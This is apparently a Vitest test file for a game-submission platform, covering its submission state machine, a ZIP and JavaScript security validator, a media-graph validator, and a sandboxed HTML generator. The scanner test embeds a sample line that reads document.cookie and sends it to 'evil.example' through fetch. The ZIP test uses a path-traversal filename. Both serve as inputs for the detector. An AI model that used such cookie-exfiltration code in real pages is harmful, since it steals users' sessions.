import { describe, expect, it } from "vitest";
import JSZip from "jszip";
import {
  assertValidStateTransition,
  canTransitionSubmissionState,
  slugifyGameTitle,
} from "@/lib/validation/submissions";
import {
  buildPhaserStarterTemplateZip,
  scanJavaScriptSource,
  validateAiMediaSubmission,
  validateGamePackageZip,
} from "@/services/validator.service";
import { buildPhaserSandboxHtml } from "@/sdk/mogg-game-sdk";

describe("Phase 2 — Submission Lifecycle State Machine", () => {
  it("permits the full canonical pipeline and revision/suspension paths", () => {
    expect(canTransitionSubmissionState("DRAFT", "SUBMITTED")).toBe(true);
    expect(canTransitionSubmissionState("SUBMITTED", "VALIDATING")).toBe(true);
    expect(canTransitionSubmissionState("VALIDATING", "PENDING")).toBe(true);
    expect(canTransitionSubmissionState("PENDING", "APPROVED")).toBe(true);
    expect(canTransitionSubmissionState("APPROVED", "FEATURED")).toBe(true);
    expect(canTransitionSubmissionState("FEATURED", "ARCHIVED")).toBe(true);
    expect(canTransitionSubmissionState("REJECTED", "DRAFT")).toBe(true);
    expect(canTransitionSubmissionState("FEATURED", "SUSPENDED")).toBe(true);
  });

  it("blocks illegal state jumps such as DRAFT -> FEATURED or PENDING -> DRAFT", () => {
    expect(() => assertValidStateTransition("DRAFT", "FEATURED")).toThrow(
      /Invalid submission state transition/
    );
    expect(() => assertValidStateTransition("PENDING", "DRAFT")).toThrow(
      /Invalid submission state transition/
    );
  });

  it("slugifies game titles cleanly", () => {
    expect(slugifyGameTitle("Cosmic Turtle Race!! #1")).toBe(
      "cosmic-turtle-race-1"
    );
  });
});

describe("Phase 2 — Automated Game Package & Security Validator", () => {
  it("passes the built-in Phaser 3 starter template ZIP cleanly", async () => {
    const starterBytes = await buildPhaserStarterTemplateZip();
    const report = await validateGamePackageZip(starterBytes, "coded");

    expect(report.passed).toBe(true);
    expect(report.errors).toHaveLength(0);
    expect(report.entryFile).toBe("index.js");
    expect(report.manifest?.runtime.engine).toBe("phaser");
  });

  it("rejects forbidden executables (.exe / .cs) and path traversal inside ZIPs", async () => {
    const zip = new JSZip();
    zip.file("../escape.js", "console.log('nope');");
    zip.file("GameLogic.cs", "class Hack {}");
    zip.file("payload.exe", "MZ...");

    const bytes = await zip.generateAsync({ type: "uint8array" });
    const report = await validateGamePackageZip(bytes, "coded");

    expect(report.passed).toBe(false);
    expect(report.errors.some((e) => e.includes("Unsafe path"))).toBe(true);
    expect(report.errors.some((e) => e.includes(".cs"))).toBe(true);
    expect(report.errors.some((e) => e.includes(".exe"))).toBe(true);
  });

  it("flags restricted network, cookie, parent DOM, and eval APIs in JS bundles", () => {
    const findings = scanJavaScriptSource(
      "index.js",
      `
      const c = document.cookie;
      fetch("https://evil.example/exfil?c=" + c);
      eval("alert(1)");
      new WebSocket("wss://evil.example");
      `
    );

    const codes = findings.map((f) => f.code);
    expect(codes).toContain("NO_COOKIES");
    expect(codes).toContain("NO_NETWORK_FETCH");
    expect(codes).toContain("NO_EVAL");
    expect(codes).toContain("NO_WEBSOCKET");
  });

  it("validates AI-generated media outcome graphs and catches broken links", () => {
    const valid = validateAiMediaSubmission({
      startNodeId: "intro",
      nodes: [
        {
          id: "intro",
          label: "Start",
          prompt: "Left or Right?",
          videoUrl: "https://cdn.example.com/intro.mp4",
          choices: [
            { label: "Go Left", nextNodeId: "win", pointsDelta: 50 },
          ],
          isEnding: false,
        },
        {
          id: "win",
          label: "Victory",
          prompt: "You survived!",
          videoUrl: "https://cdn.example.com/win.mp4",
          choices: [],
          isEnding: true,
        },
      ],
    });
    expect(valid.passed).toBe(true);
    expect(valid.manifest?.runtime.engine).toBe("mogg-media-tree");

    const broken = validateAiMediaSubmission({
      startNodeId: "intro",
      nodes: [
        {
          id: "intro",
          label: "Start",
          prompt: "Left?",
          videoUrl: "https://cdn.example.com/intro.mp4",
          choices: [
            { label: "Missing", nextNodeId: "does_not_exist", pointsDelta: 10 },
          ],
          isEnding: false,
        },
      ],
    });
    expect(broken.passed).toBe(false);
    expect(broken.errors[0]).toContain("missing node");
  });
});

describe("Phase 2 — Isolated Browser Sandbox HTML Generator", () => {
  it("enforces strict connect-src 'none' CSP and embeds MoggSDK bridge", () => {
    const html = buildPhaserSandboxHtml({
      title: "Cosmic Turtle Dash",
      entryJsCode: "window.MoggSDK.ready();",
      nonce: "nonce-abc-123",
      r2PublicBaseUrl: "https://pub-example.r2.dev",
    });

    expect(html).toContain("connect-src 'none'");
    expect(html).toContain("frame-ancestors 'none'");
    expect(html).toContain("window.MoggSDK = Object.freeze");
    expect(html).toContain("nonce-abc-123");
  });
});
